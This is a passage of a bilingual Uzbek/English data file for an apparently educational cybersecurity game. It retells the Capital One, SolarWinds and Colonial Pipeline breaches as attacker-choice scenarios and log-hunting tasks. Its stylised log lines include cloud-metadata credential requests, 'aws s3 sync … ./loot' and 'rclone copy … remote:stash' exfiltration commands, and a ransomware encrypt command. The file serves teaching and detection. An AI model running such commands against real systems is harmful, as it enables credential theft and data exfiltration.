              t("Kalitlarni forumda sotish", "Sell the keys on a forum"),
              t(
                "Hujumchining maqsadi ma’lumotning o‘zi edi.",
                "The data itself was the goal.",
              ),
            ),
            no(
              t("Rolga yangi parol qo‘yish", "Set a new password on the role"),
              t(
                "IAM rolining paroli yo‘q — u vaqtinchalik kalitlar bilan ishlaydi.",
                "IAM roles have no password — they work with temporary keys.",
              ),
            ),
          ],
          hit: ["role"],
          path: ["meta", "role"],
          log: "export AWS_SESSION_TOKEN=… ; aws s3 ls  → 700+ buckets/folders",
        },
        {
          tactic: TACTIC.exfil,
          situation: t(
            "Omborlarda kredit arizalari: ismlar, manzillar, daromadlar, ba’zi SSN va bank hisob raqamlari.",
            "The buckets hold credit applications: names, addresses, incomes, some SSNs and bank account numbers.",
          ),
          moves: [
            no(
              t("Omborlarni o‘chirish", "Delete the buckets"),
              t(
                "Bu darhol sezilardi va hujumchiga foyda bermasdi.",
                "That would be noticed at once and gain her nothing.",
              ),
            ),
            no(
              t(
                "Har bir faylni brauzerda birma-bir ochish",
                "Open every file in a browser one by one",
              ),
              t(
                "Yuz millionlab yozuvni qo‘lda ochib bo‘lmaydi; bulut API buni bitta buyruq bilan qiladi.",
                "Nobody opens hundreds of millions of records by hand; the cloud API does it in one command.",
              ),
            ),
            ok(
              t(
                "“aws s3 sync” bilan omborlarni o‘z serveriga nusxalash",
                "Copy the buckets to her own server with “aws s3 sync”",
              ),
              t(
                "~30 GB ma’lumot ko‘chirildi: ~140 ming SSN va ~80 ming bank hisob raqami ham. API chaqiruvlari jurnalga yozilgan, lekin o‘sha paytda hech kim sezmagan.",
                "About 30 GB was copied, including ~140,000 SSNs and ~80,000 bank account numbers. The API calls were logged, but nobody noticed at the time.",
              ),
            ),
          ],
          hit: ["s3", "people"],
          path: ["role", "s3"],
          log: "aws s3 sync s3://… ./loot  → 30 GB",
        },
      ],
      impact: t(
        "Bank buzilganini 4 oy o‘tib bildi: hujumchi jarayon haqida GitHub’da ochiq yozgan, kimdir buni ko‘rib, bankning mas’uliyatli oshkor qilish manziliga xabar bergan. Hujumchi bir necha kunda hibsga olindi. ~100 million amerikalik va ~6 million kanadalik ta’sirlandi; Capital One regulyatorga 80 million dollar jarima to‘ladi. Shundan keyin AWS har bir so‘rovga maxsus token talab qiladigan IMDSv2’ni chiqardi (2019-yil noyabr).",
        "The bank learned of the breach four months later: the attacker had written about it openly on GitHub, and someone reported it to the bank’s responsible-disclosure address. She was arrested within days. About 100 million Americans and 6 million Canadians were affected; Capital One paid an $80 million penalty. Afterwards AWS released IMDSv2, which requires a session token on every request (November 2019).",
      ),
    },
  },
  {
    id: 9,
    group: CAPITALONE,
    title: t("Capital One: bulut jurnallari", "Capital One: the cloud logs"),
    minutes: 8,
    intro: t(
      "Bulutda har bir API chaqiruvi jurnalga yoziladi (AWS’da — CloudTrail). Capital One hujumi ham to‘liq yozib olingan edi — faqat uni o‘qiydigan odam yoki qoida yo‘q edi.",
      "In the cloud every API call is logged (on AWS, in CloudTrail). The Capital One attack was fully recorded too — there was just no person or rule reading it.",
    ),
    analogy: t(
      "Do‘kon kamerasi hamma narsani yozadi, lekin hech kim ekranni kuzatmasa, o‘g‘irlik ertasiga faqat bo‘m-bo‘sh javonlardan bilinadi.",
      "A shop camera records everything, but if nobody watches the screen, the theft is only discovered from the empty shelves next day.",
    ),
    theory: [
      t(
        "Birinchi belgi: WAF tashqi mijoz nomidan ichki 169.254.169.254 manziliga so‘rov uzatgan. Hech bir oddiy mijozga bu manzil kerak emas.",
        "First sign: the WAF forwarded an outside client’s request to the internal 169.254.169.254. No normal client ever needs that address.",
      ),
      t(
        "Ikkinchi belgi: server roli kalitlari o‘z serveridan emas, tashqi (Tor) manzildan ishlatilgan. AWS GuardDuty’da aynan shunga mo‘ljallangan ogohlantirish bor: “instansiya kalitlari tashqarida ishlatildi”.",
        "Second sign: the server role’s keys were used from an outside (Tor) address instead of their own server. AWS GuardDuty has an alert for exactly that: “instance credentials used outside”.",
      ),
      t(
        "Uchinchi belgi: WAF’ga S3 omborlari ro‘yxati umuman kerak emas. Rolning odatdagi xatti-harakatidan chetga chiqish — tahdid ovining asosiy usuli.",
        "Third sign: a WAF never needs to list S3 buckets. A role leaving its normal behaviour is a core threat-hunting signal.",
      ),
    ],
    task: t(
      "WAF va CloudTrail jurnallaridan hujumga tegishli barcha yozuvlarni belgilang.",
      "Flag every WAF and CloudTrail entry that belongs to the attack.",
    ),
    hint: t(
      "Ikki narsani kuzating: 169.254.169.254 manzili va ISRM-WAF-Role rolining tashqi 192.0.2.66 manzildan ishlatilishi. Ichki 10.x manzillardan o‘z rollari bilan ishlagan ilovalar — normal.",
      "Track two things: the 169.254.169.254 address and the ISRM-WAF-Role being used from the outside address 192.0.2.66. Apps using their own roles from internal 10.x addresses are normal.",
    ),
    widget: {
      type: "loghunt",
      source: "waf-01 proxy.log + CloudTrail",
      lines: [
        "2019-03-22T05:10:02Z waf-01  GET /apply/step1 → app-3:8443 200 client=198.51.100.40",
        "2019-03-22T05:10:15Z waf-01  GET /apply/step2 → app-3:8443 200 client=198.51.100.40",
        "2019-03-22T05:11:40Z waf-01  GET http://169.254.169.254/latest/meta-data/ 200 client=192.0.2.66",
        "2019-03-22T05:11:52Z waf-01  GET http://169.254.169.254/latest/meta-data/iam/security-credentials/ISRM-WAF-Role 200 client=192.0.2.66",
        "2019-03-22T05:12:30Z cloudtrail sts:GetCallerIdentity role=ISRM-WAF-Role src=192.0.2.66",
        "2019-03-22T05:12:41Z cloudtrail s3:ListBuckets role=ISRM-WAF-Role src=192.0.2.66",
        "2019-03-22T05:13:00Z cloudtrail s3:GetObject role=app-3-Role bucket=apply-docs src=10.1.3.17",
        "2019-03-22T05:13:05Z cloudtrail s3:GetObject role=ISRM-WAF-Role bucket=cc-applications-2015 src=192.0.2.66 (×51 230)",
        "2019-03-22T05:14:20Z waf-01  GET /apply/done → app-3:8443 200 client=198.51.100.40",
        "2019-03-22T05:15:00Z cloudtrail s3:PutObject role=backup-Role bucket=nightly src=10.1.9.4",
      ],
      bad: [2, 3, 4, 5, 7],
      why: t(
        "Zanjir jurnalda to‘liq ko‘rinadi: WAF orqali metadata xizmatiga ikki so‘rov (SSRF), keyin o‘g‘irlangan rol kalitlari bilan tashqi manzildan “men kimman?”, omborlar ro‘yxati va o‘n minglab fayl yuklash. Mijozning ariza sahifalari, ilovaning o‘z roli va tungi zaxira — oddiy ish.",
        "The whole chain is in the log: two requests to the metadata service through the WAF (SSRF), then, with the stolen role keys from an outside address, “who am I?”, a bucket listing and tens of thousands of downloads. The customer’s application pages, the app’s own role and the nightly backup are routine.",
      ),
    },
  },

  // --- SolarWinds --------------------------------------------------------------
  {
    id: 10,
    group: SOLARWINDS,
    title: t(
      "SolarWinds: imzolangan orqa eshik",
      "SolarWinds: a signed backdoor",
    ),
    minutes: 10,
    intro: t(
      "2020-yilda AQSh Moliya, Savdo va Ichki xavfsizlik vazirliklari, Microsoft va FireEye kabi kompaniyalar oylab kuzatilganini bildi. Hujumchilar ularga to‘g‘ridan to‘g‘ri hujum qilmagan — ular hamma ishonadigan dastur yangilanishi ichiga kirib olgan.",
      "In 2020 the US Treasury, Commerce and Homeland Security departments and companies like Microsoft and FireEye learned they had been watched for months. The attackers never hit them directly — they hid inside a software update everyone trusted.",
    ),
    analogy: t(
      "Shahardagi barcha uylarni birma-bir ochish o‘rniga, qulf zavodiga kirib, har bir yangi qulfga o‘zingiz uchun maxfiy kalit teshigi qo‘shish.",
      "Instead of picking every house lock in town, sneaking into the lock factory and adding a secret keyhole for yourself to every new lock.",
    ),
    theory: [
      t(
        "Ta’minot zanjiri (supply chain) hujumi — yetkazib beruvchini buzib, uning mahsuloti orqali mijozlariga yetib borish. SolarWinds Orion tarmoqni kuzatish dasturi bo‘lgani uchun keng huquqlarga ega edi va 30 mingdan ortiq tashkilotda ishlatilardi.",
        "A supply chain attack breaks into a supplier to reach its customers through its product. SolarWinds Orion monitors networks, so it held broad rights, and more than 30,000 organisations used it.",
      ),
      t(
        "SUNSPOT dasturi build serverida yig‘ish jarayonini kuzatib, faqat kompilyatsiya paytida bitta manba faylni SUNBURST orqa eshigi bor nusxaga almashtirgan. Manba kod omborida o‘zgarish ko‘rinmagan, tayyor dastur esa SolarWinds’ning haqiqiy imzosi bilan imzolangan.",
        "SUNSPOT watched the build server and, only during compilation, swapped one source file for a copy with the SUNBURST backdoor. Nothing changed in the source repository, and the result was signed with SolarWinds’ real certificate.",
      ),
      t(
        "Raqamli imzo dastur kimdan kelganini va yo‘lda o‘zgarmaganini isbotlaydi — lekin u dastur xavfsiz ekanini isbotlamaydi. Agar zarar imzolashdan oldin qo‘shilsa, imzo zararli kodni ham “kafolatlaydi”.",
        "A digital signature proves who a program came from and that it wasn’t changed on the way — not that it is safe. If the harm is added before signing, the signature vouches for it too.",
      ),
    ],
    task: t(
      "Hujumchi o‘rnida SolarWinds build serveridan tanlangan davlat idoralarining pochtasigacha yetib boring.",
      "As the attacker, get from the SolarWinds build server to the mailboxes of chosen government agencies.",
    ),
    hint: t(
      "Bu hujumning asosiy qoidasi — sezilmaslik. Shovqinli har qanday qadam noto‘g‘ri.",
      "This attack’s first rule was stealth. Any noisy step is the wrong one.",
    ),
    widget: {
      type: "chain",
      nodes: [
        {
          id: "attacker",
          label: t("APT29 (SVR)", "APT29 (SVR)"),
          kind: "attacker",
          x: 9,
          y: 50,
        },
        {
          id: "build",
          label: t("SolarWinds build serveri", "SolarWinds build server"),
          kind: "build",
          x: 31,
          y: 22,
        },
        {
          id: "update",
          label: t("Orion yangilanishi (imzolangan)", "Orion update (signed)"),
          kind: "cloud",
          x: 31,
          y: 80,
        },
        {
          id: "customers",
          label: t("~18 000 Orion mijozi", "~18,000 Orion customers"),
          kind: "users",
          x: 57,
          y: 50,
        },
        {
          id: "dns",
          label: t("avsvmcloud.com (C2 DNS)", "avsvmcloud.com (C2 DNS)"),
          kind: "dns",
          x: 84,
          y: 20,
        },
        {
          id: "gov",
          label: t(
            "Tanlangan nishonlar: vazirliklar, Microsoft, FireEye",
            "Chosen targets: departments, Microsoft, FireEye",
          ),
          kind: "mail",
          x: 84,
          y: 80,
        },
      ],
      start: ["attacker"],
      stages: [
        {
          tactic: TACTIC.supply,
          situation: t(
            "2019-yil. Hujumchilar minglab davlat va xususiy tashkilotlarga kirmoqchi. Ularning ko‘pi bir xil monitoring dasturi — SolarWinds Orion’dan foydalanadi.",
            "2019. The attackers want into thousands of government and private organisations. Many of them run the same monitoring software — SolarWinds Orion.",
          ),
          moves: [
            no(
              t(
                "Har bir tashkilotga alohida hujum qilish",
                "Attack each organisation separately",
              ),
              t(
                "Bu yillar oladi va har birida qo‘lga tushish xavfi bor.",
                "That takes years and risks getting caught every time.",
              ),
            ),
            ok(
              t(
                "SolarWinds’ning o‘z tarmog‘iga va dasturni yig‘uvchi muhitga kirish",
                "Break into SolarWinds’ own network and build environment",
              ),
              t(
                "Bitta yetkazib beruvchini buzib, uning barcha mijozlariga yetib borish — ta’minot zanjiri hujumi.",
                "Breaking one supplier to reach all its customers — a supply chain attack.",
              ),
            ),
            no(
              t(
                "Orion’ning soxta saytini ochish",
                "Set up a fake Orion website",
              ),
              t(
                "Korporativ mijozlar dasturni rasmiy yangilanishdan oladi; soxta sayt deyarli hech kimni aldamaydi.",
                "Corporate customers take updates from the official channel; a fake site fools almost nobody.",
              ),
            ),
          ],
          hit: ["build"],
          path: ["attacker", "build"],
          log: "access solarwinds corp → build environment (2019)",
        },
        {
          tactic: TACTIC.exec,
          situation: t(
            "Build serveri qo‘lda. Agar manba kod o‘zgartirilsa, dasturchilar uni kod tekshiruvida ko‘rib qolishi mumkin.",
            "The build server is taken. If the source code changes, developers may spot it in code review.",
          ),
          moves: [
            no(
              t(
                "Git omboriga zararli commit qo‘shish",
                "Push a malicious commit to Git",
              ),
              t(
                "Commit tarixda qoladi va kod tekshiruvida topilishi mumkin edi.",
                "A commit stays in history and could be found in review.",
              ),
            ),
            ok(
              t(
                "Build paytida ishlaydigan dastur (SUNSPOT) bilan faqat kompilyatsiya vaqtida orqa eshik (SUNBURST) qo‘shish",
                "Use a build-time implant (SUNSPOT) to add the backdoor (SUNBURST) only during compilation",
              ),
              t(
                "Ombordagi kod toza qoldi, natijadagi DLL esa SolarWinds’ning haqiqiy sertifikati bilan imzolandi.",
                "The code in the repository stayed clean, while the resulting DLL was signed with SolarWinds’ real certificate.",
              ),
            ),
            no(
              t(
                "Imzolash kalitini o‘g‘irlab, alohida soxta dastur tarqatish",
                "Steal the signing key and ship a separate fake program",
              ),
              t(
                "Unda dastur rasmiy yangilanish kanalidan kelmasdi. Hujumchilarga aynan rasmiy kanal kerak edi.",
                "Then it wouldn’t arrive through the official update channel, which was exactly what they needed.",
              ),
            ),
          ],
          hit: ["update"],
          path: ["build", "update"],
          log: "SUNSPOT: watch MsBuild.exe → swap BusinessLayer source → build → restore original",
        },
        {
          tactic: TACTIC.access,
          situation: t(
            "2020-yil mart–iyun. Zararlangan Orion versiyalari rasmiy yangilanish sifatida chiqdi.",
            "March–June 2020. The tainted Orion versions ship as official updates.",
          ),
          moves: [
            ok(
              t(
                "Imzolangan yangilanish oddiy yo‘l bilan mijozlarga tarqalishini kutish",
                "Wait while the signed update reaches customers the normal way",
              ),
              t(
                "~18 000 mijoz zararlangan yangilanishni o‘rnatdi: imzo to‘g‘ri, manba rasmiy — shubha uchun sabab yo‘q edi.",
                "About 18,000 customers installed it: valid signature, official source — no reason for suspicion.",
              ),
            ),
            no(
              t(
                "Mijozlarga “zudlik bilan yangilang” degan xat yuborish",
                "Email customers “update urgently”",
              ),
              t(
                "Kerak emasdi; rejali yangilanishlar hammasini o‘zi qildi.",
                "Not needed; scheduled updates did it all.",
              ),
            ),
            no(
              t(
                "Yangilanishni torrentlarda tarqatish",
                "Share the update on torrents",
              ),
              t(
                "Korporativ mijozlar dasturni faqat rasmiy manbadan oladi.",
                "Corporate customers only install from the official source.",
              ),
            ),
          ],
          hit: ["customers"],
          path: ["update", "customers"],
          log: "Orion 2019.4 HF5 … 2020.2.1 → ~18 000 installs",
        },
        {
          tactic: TACTIC.c2,
          situation: t(
            "Orqa eshik endi minglab tashkilot ichida.",
            "The backdoor now sits inside thousands of organisations.",
          ),
          moves: [
            no(
              t(
                "O‘rnatilgan zahoti barcha fayllarni hujumchiga yuborish",
                "Send every file to the attacker right after install",
              ),
              t(
                "Bu darhol sezilardi va minglab tarmoqda shovqin ko‘tarardi.",
                "That would be noticed at once in thousands of networks.",
              ),
            ),
            ok(
              t(
                "12–14 kun jim turib, so‘ng tashkilot nomini avsvmcloud.com subdomeni ichida DNS so‘rov bilan yuborish",
                "Sleep 12–14 days, then send the organisation’s name encoded in a DNS query for an avsvmcloud.com subdomain",
              ),
              t(
                "Uzoq kutish va oddiy DNS so‘rov Orion’ning odatiy trafigiga o‘xshardi. Orqa eshik tahlil vositalarini ko‘rsa, ishlamay qolgan.",
                "The long sleep and a plain DNS query looked like normal Orion traffic. If the backdoor saw analysis tools, it stayed silent.",
              ),
            ),
            no(
              t(
                "Orion ekranida xabar chiqarish",
                "Show a message in Orion’s window",
              ),
              t(
                "Maqsad — iloji boricha sezilmaslik.",
                "The goal was to stay unseen.",
              ),
            ),
          ],
          hit: ["dns"],
          path: ["customers", "dns"],
          log: "nslookup 7cbtailjomqle1pjvr2d32n5i.appsync-api.eu-west-1.avsvmcloud.com",
        },
        {
          tactic: TACTIC.lateral,
          situation: t(
            "Minglab tashkilot “qo‘ng‘iroq qildi”. Qaysilariga davom etish kerak?",
            "Thousands of organisations have “called home”. Which ones to pursue?",
          ),
          moves: [
            no(
              t(
                "Barcha 18 000 tashkilotga to‘lov dasturi o‘rnatish",
                "Deploy ransomware to all 18,000",
              ),
              t(
                "Bu josuslik operatsiyasi edi; shovqin hujumchilarga zarar.",
                "This was espionage; noise would only hurt them.",
              ),
            ),
            ok(
              t(
                "Faqat qiziq nishonlarni (100 ga yaqin) tanlab, ularga ikkinchi bosqich vositalarini yuborish va pochtaga kirish",
                "Pick only the interesting targets (about 100), send them second-stage tools and get into their email",
              ),
              t(
                "Ko‘pchilik mijozda orqa eshik jim o‘chirildi. Tanlangan idoralarda esa hujumchilar oylab pochtani o‘qidi — ba’zilarida SAML tokenlarini soxtalashtirib (Golden SAML).",
                "Most customers’ backdoors were quietly retired. In the chosen ones the attackers read email for months — in some by forging SAML tokens (Golden SAML).",
              ),
            ),
            no(
              t(
                "Hamma joyda bir vaqtda ma’lumot o‘chirish",
                "Wipe data everywhere at once",
              ),
              t(
                "Shovqinli va josuslik maqsadiga zid.",
                "Noisy and against the goal of spying.",
              ),
            ),
          ],
          hit: ["gov"],
          path: ["dns", "gov"],
          log: "stage2 → TEARDROP / Cobalt Strike → mail.read (selected victims only)",
        },
      ],
      impact: t(
        "Hujum 2020-yil dekabrda oshkor bo‘ldi: FireEye o‘z red team vositalari o‘g‘irlanganini tekshirib, manba Orion yangilanishi ekanini topdi. Microsoft va GoDaddy avsvmcloud.com domenini nazoratga olib, uni kill-switch sifatida ishlatdi. 2021-yil aprelda AQSh hujumni Rossiya tashqi razvedkasiga (SVR, APT29) nisbat berdi. Orqa eshik 9 oyga yaqin sezilmagan.",
        "The attack came to light in December 2020: FireEye, investigating the theft of its red-team tools, traced it to the Orion update. Microsoft and GoDaddy seized avsvmcloud.com and turned it into a kill switch. In April 2021 the US attributed the attack to Russia’s foreign intelligence service (SVR, APT29). The backdoor went unnoticed for about nine months.",
      ),
    },
  },
  {
    id: 11,
    group: SOLARWINDS,
    title: t("SolarWinds: vaqt chizig‘i", "SolarWinds: the timeline"),
    minutes: 6,
    intro: t(
      "SolarWinds hujumi bir yildan ortiq davom etgan va puxta rejalashtirilgan. Uning vaqt chizig‘i hujumchilar qanchalik sabrli bo‘lganini ko‘rsatadi: avval sinov, keyin haqiqiy hujum, keyin izlarni tozalash.",
      "The SolarWinds attack ran for over a year and was carefully planned. Its timeline shows how patient the attackers were: first a test, then the real thing, then cleaning up.",
    ),
    analogy: t(
      "Professional o‘g‘ri avval bo‘sh qutini olib o‘tib, qo‘riqchi sezmasligini tekshiradi — keyingina haqiqiy yukni olib chiqadi.",
      "A professional thief first carries an empty box past the guard to check he isn’t noticed — only then the real load.",
    ),
    theory: [
      t(
        "2019-yil oktabrda hujumchilar Orion’ga zararsiz sinov kodini qo‘shib, usul ishlashini va sezilmasligini tekshirgan. Haqiqiy orqa eshik faqat 2020-yil fevralda qo‘shilgan.",
        "In October 2019 the attackers added harmless test code to Orion to check that the method worked unnoticed. The real backdoor went in only in February 2020.",
      ),
      t(
        "Hujumni xavfsizlik kompaniyasi FireEye topdi — o‘zi qurbon bo‘lgani uchun. Bu sohada tez-tez uchraydi: eng katta hujumlarni ko‘pincha kuchli tahlilchi jamoasi bor qurbon fosh qiladi.",
        "The security company FireEye found the attack — because it was a victim. This is common: big attacks are often exposed by a victim with a strong analyst team.",
      ),
    ],
    task: t(
      "8 ta voqeani haqiqiy tartibda joylashtiring.",
      "Put the 8 events in their real order.",
    ),
    hint: t(
      "Kirish → sinov → haqiqiy kod → tarqatish → izlarni tozalash → FireEye → ommaviy oshkor → aybdorni aniqlash.",
      "Break-in → test → real code → shipping → cleanup → FireEye → public disclosure → naming the culprit.",
    ),
    widget: {
      type: "timeline",
      events: [
        {
          when: t("2019-yil sentyabr", "Sep 2019"),
          what: t(
            "Hujumchilar SolarWinds tarmog‘iga kirdi.",
            "The attackers get into the SolarWinds network.",
          ),
        },
        {
          when: t("2019-yil oktabr", "Oct 2019"),
          what: t(
            "Orion’ga zararsiz sinov kodi qo‘shildi — usul tekshirildi.",
            "Harmless test code is added to Orion — the method is tried out.",
          ),
        },
        {
          when: t("2020-yil fevral", "Feb 2020"),
          what: t(
            "SUNSPOT build paytida SUNBURST orqa eshigini qo‘sha boshladi.",
            "SUNSPOT starts adding the SUNBURST backdoor during builds.",
          ),
        },
        {
          when: t("2020-yil mart", "Mar 2020"),
          what: t(
            "Zararlangan Orion yangilanishlari mijozlarga chiqarila boshladi.",
            "Tainted Orion updates start shipping to customers.",
          ),
        },
        {
          when: t("2020-yil iyun", "Jun 2020"),
          what: t(
            "Hujumchilar build serveridan SUNSPOT’ni olib tashlab, izlarini tozaladi.",
            "The attackers remove SUNSPOT from the build server and clean up.",
          ),
        },
        {
          when: t("2020-yil 8-dekabr", "8 Dec 2020"),
          what: t(
            "FireEye buzilganini va red team vositalari o‘g‘irlanganini e’lon qildi.",
            "FireEye announces it was breached and its red-team tools stolen.",
          ),
        },
        {
          when: t("2020-yil 13-dekabr", "13 Dec 2020"),
          what: t(
            "SUNBURST ommaga oshkor qilindi; CISA federal idoralarga Orion’ni darhol uzishni buyurdi.",
            "SUNBURST is disclosed; CISA orders federal agencies to disconnect Orion at once.",
          ),
        },
        {
          when: t("2021-yil aprel", "Apr 2021"),
          what: t(
            "AQSh hujumni rasman Rossiya SVR’iga nisbat berib, sanksiyalar e’lon qildi.",
            "The US formally attributes the attack to Russia’s SVR and announces sanctions.",
          ),
        },
      ],
    },
  },

  // --- Colonial Pipeline -------------------------------------------------------
  {
    id: 12,
    group: COLONIAL,
    title: t(
      "Colonial Pipeline: quvur to‘xtadi",
      "Colonial Pipeline: the pipeline stops",
    ),
    minutes: 9,
    intro: t(
      "2021-yil may oyida AQSh Sharqiy qirg‘og‘i yoqilg‘isining ~45 foizini tashiydigan quvur 6 kun to‘xtadi. Yoqilg‘i shoxobchalarida navbatlar paydo bo‘ldi. Hammasi MFA’siz qolgan bitta eski VPN hisobidan boshlandi.",
      "In May 2021 the pipeline carrying about 45% of the US East Coast’s fuel stopped for six days. Queues formed at petrol stations. It all started with one old VPN account without MFA.",
    ),
    analogy: t(
      "Ishdan ketgan xodimning kalit-kartasi o‘chirilmagan — va kimdir uni ko‘chada topib olgan.",
      "A former employee’s key card was never cancelled — and someone found it in the street.",
    ),
    theory: [
      t(
        "DarkSide — “xizmat sifatidagi to‘lov dasturi” (RaaS): guruh dasturni yaratadi, “hamkorlar” esa qurbonlarga hujum qilib, to‘lovni bo‘lishadi.",
        "DarkSide ran ransomware as a service (RaaS): the group builds the malware and “affiliates” attack victims and split the ransom.",
      ),
      t(
        "Ikki tomonlama tovlamachilik: fayllar shifrlanishidan oldin ma’lumot o‘g‘irlanadi. Qurbonda zaxira nusxa bo‘lsa ham, “to‘lamasang — e’lon qilamiz” degan tahdid qoladi.",
        "Double extortion: data is stolen before files are encrypted. Even a victim with backups faces “pay or we publish”.",
      ),
      t(
        "IT va OT: IT — ofis tarmog‘i (pochta, billing), OT — jismoniy jarayonlarni boshqaruvchi tarmoq (nasoslar, klapanlar). Hujumchilar OT’ga yetmagan, lekin kompaniya billing ishlamagani va xavf tarqalishidan qo‘rqib quvurni o‘zi to‘xtatgan.",
        "IT and OT: IT is the office network (email, billing); OT runs physical processes (pumps, valves). The attackers never reached OT, but the company shut the pipeline itself because billing was down and it feared the attack would spread.",
      ),
    ],
    task: t(
      "Hujumchi o‘rnida sizib chiqqan paroldan to‘lov talabigacha bo‘lgan yo‘lni bosib o‘ting.",
      "Play the attacker from a leaked password to the ransom demand.",
    ),
    hint: t(
      "Bu hujumda texnik zaiflik umuman ishlatilmagan — faqat to‘g‘ri login va parol, va ikkinchi omilning yo‘qligi.",
      "No technical flaw was used here at all — only a valid username and password, and no second factor.",
    ),
    widget: {
      type: "chain",
      nodes: [
        {
          id: "attacker",
          label: t("DarkSide hamkori", "DarkSide affiliate"),
          kind: "attacker",
          x: 9,
          y: 50,
        },
        {
          id: "leak",
          label: t("Sizib chiqqan parollar bazasi", "Leaked password dump"),
          kind: "key",
          x: 30,
          y: 18,
        },
        {
          id: "vpn",
          label: t("Eski VPN hisobi (MFA yo‘q)", "Old VPN account (no MFA)"),
          kind: "key",
          x: 30,
          y: 80,
        },
        {
          id: "it",
          label: t("IT tarmog‘i va billing", "IT network and billing"),
          kind: "server",
          x: 57,
          y: 50,
        },
        {
          id: "data",
          label: t("~100 GB korporativ ma’lumot", "~100 GB of company data"),
          kind: "database",
          x: 57,
          y: 14,
        },
        {
          id: "ot",
          label: t("Quvur boshqaruvi (OT)", "Pipeline control (OT)"),
          kind: "factory",
          x: 85,
          y: 28,
        },
        {
          id: "fuel",
          label: t("Sharqiy qirg‘oq yoqilg‘isi", "East Coast fuel supply"),
          kind: "users",
          x: 85,
          y: 78,
        },
      ],
      start: ["attacker"],
      stages: [
        {
          tactic: TACTIC.creds,
          situation: t(
            "2021-yil aprel. Kompaniyada endi ishlatilmaydigan, lekin o‘chirilmagan eski VPN hisobi bor. Uning paroli boshqa joydan sizib chiqqan parollar orasida.",
            "April 2021. The company has an old VPN account nobody uses but nobody removed. Its password is among passwords leaked from elsewhere.",
          ),
          moves: [
            no(
              t("Zero-day zaiflik sotib olish", "Buy a zero-day exploit"),
              t(
                "Qimmat va keraksiz — tayyor parol bor edi.",
                "Expensive and unnecessary — a ready password existed.",
              ),
            ),
            no(
              t(
                "Ofisga kirib, kompyuterga fleshka ulash",
                "Walk into the office and plug in a USB stick",
              ),
              t(
                "Masofaviy kirish usuli bor ekan, jismoniy xavfga hojat yo‘q.",
                "With remote access available, there’s no need for physical risk.",
              ),
            ),
            ok(
              t(
                "Sizib chiqqan parollar bazasidan shu hisob parolini topish",
                "Find this account’s password in a leaked password dump",
              ),
              t(
                "Kompaniya rahbarining Kongressdagi so‘zlariga ko‘ra, parol qorong‘i internetdagi sizib chiqqan parollar orasida bo‘lgan — ehtimol boshqa saytda ham ishlatilgan.",
                "According to the CEO’s testimony to Congress, the password was among leaked passwords on the dark web — likely reused on another site.",
              ),
            ),
          ],
          hit: ["leak"],
          path: ["attacker", "leak"],
          log: "grep -i colonial leak-2021.txt → vpn_user : ********",
        },
        {
          tactic: TACTIC.access,
          situation: t("2021-yil 29-aprel.", "29 April 2021."),
          moves: [
            ok(
              t(
                "Shu login va parol bilan VPN orqali korporativ tarmoqqa kirish",
                "Log in to the corporate network through the VPN with those credentials",
              ),
              t(
                "VPN hisobida ko‘p faktorli autentifikatsiya (MFA) yo‘q edi — to‘g‘ri parolning o‘zi yetarli bo‘ldi.",
                "The VPN account had no multi-factor authentication — the right password was enough.",
              ),
            ),
            no(
              t("VPN serveriga DDoS hujumi", "DDoS the VPN server"),
              t(
                "VPN’ni o‘chirish kirish bermaydi.",
                "Knocking the VPN over gives no access.",
              ),
            ),
            no(
              t(
                "Xodimga qo‘ng‘iroq qilib, SMS kodni so‘rash",
                "Call an employee and ask for the SMS code",
              ),
              t(
                "SMS kod so‘ralmagan — MFA umuman yoqilmagan edi.",
                "No code was asked for — MFA wasn’t enabled at all.",
              ),
            ),
          ],
          hit: ["vpn"],
          path: ["leak", "vpn"],
          log: "vpn connect --user vpn_user → OK (no second factor)",
        },
        {
          tactic: TACTIC.exfil,
          situation: t(
            "Hujumchi IT tarmog‘ida.",
            "The attacker is inside the IT network.",
          ),
          moves: [
            no(
              t(
                "Darhol hamma narsani shifrlash",
                "Encrypt everything immediately",
              ),
              t(
                "Avval ma’lumot olinadi — shunda zaxira nusxasi bor qurbon ham to‘lovga majbur bo‘ladi.",
                "Data comes first — then even a victim with backups is pressed to pay.",
              ),
            ),
            ok(
              t(
                "Tarmoqni o‘rganib, 2 soat ichida ~100 GB ma’lumotni yuklab olish",
                "Explore the network and pull ~100 GB of data in two hours",
              ),
              t(
                "Ikki tomonlama tovlamachilik: shifrlashdan oldin o‘g‘irlangan ma’lumot qo‘shimcha bosim vositasi bo‘ladi.",
                "Double extortion: data stolen before encryption becomes extra leverage.",
              ),
            ),
            no(
              t("Bir yil jim kuzatish", "Watch silently for a year"),
              t(
                "To‘lov dasturi guruhlari tez ishlaydi: maqsad — pul.",
                "Ransomware crews move fast: the goal is money.",
              ),
            ),
          ],
          hit: ["it", "data"],
          path: ["vpn", "it"],
          log: "rclone copy \\\\fs01\\share remote:stash → 100 GB in 2h",
        },
        {
          tactic: TACTIC.impact,
          situation: t(
            "2021-yil 7-may. Ma’lumot olindi.",
            "7 May 2021. The data is out.",
          ),
          moves: [
            no(
              t(
                "Quvur klapanlarini masofadan boshqarish",
                "Take remote control of the pipeline valves",
              ),
              t(
                "Hujumchilar OT tizimlariga kirmagan — buni kompaniya va tergov tasdiqlagan.",
                "The attackers never got into OT — the company and investigators confirmed it.",
              ),
            ),
            ok(
              t(
                "IT tarmog‘idagi kompyuterlarni DarkSide to‘lov dasturi bilan shifrlash va bitkoinda to‘lov talab qilish",
                "Encrypt the IT network with DarkSide ransomware and demand bitcoin",
              ),
              t(
                "Billing tizimi ishdan chiqdi. Colonial 75 BTC (~4,4 mln $) to‘ladi, lekin dekriptor juda sekin ishlagani uchun ko‘p tizim zaxiradan tiklandi. FBI keyin 63,7 BTC’ni qaytarib oldi.",
                "Billing went down. Colonial paid 75 BTC (~$4.4M), but the decryptor was so slow that many systems were restored from backup. The FBI later recovered 63.7 BTC.",
              ),
            ),
            no(
              t(
                "Ma’lumotlarni o‘chirib, hech narsa talab qilmaslik",
                "Wipe the data and ask for nothing",
              ),
              t(
                "To‘lov dasturi guruhining maqsadi — pul.",
                "A ransomware crew wants money.",
              ),
            ),
          ],
          hit: [],
          path: ["it", "attacker"],
          log: "darkside.exe --encrypt \\\\it\\* → README.<id>.TXT (ransom)",
        },
      ],
      impact: t(
